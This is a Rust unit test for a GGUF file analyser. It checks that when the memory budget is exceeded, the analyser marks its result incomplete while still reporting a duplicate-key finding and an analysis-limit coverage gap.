fn budget_refusal_is_incomplete_with_findings_so_far() {
    let g = Gguf::new()
        .kv_str("general.name", "a")
        .kv_str("general.name", "b")
        .tensor("t", &[4], F32, 0);
    let mut data = vec![0u8; 16];
    data.resize(16 + 2048, 0x11);
    let file = g.build(&[], &data);
    // Room for the page cache only: the 2 KiB overlay buffer is refused.
    let b = Budget::new(BudgetLimits::from_engine_limits(
        Instant::now() + Duration::from_secs(60),
        len64(crate::source::PAGE_SIZE * crate::source::PAGE_COUNT) + 1024,
        0,
        StepCaps::DEFAULT,
    ));
    let src = SliceSource::new(file, "t");
    let a = analyse_gguf(&src, &b, Profile::Quick).unwrap();
    assert!(matches!(a.incomplete, Some(Limit::Memory { .. })), "{:?}", a.incomplete);
    assert!(has(&a, rules::DUPLICATE));
    assert_eq!(gap(&a), Some(CoverageGap::AnalysisLimit));
}
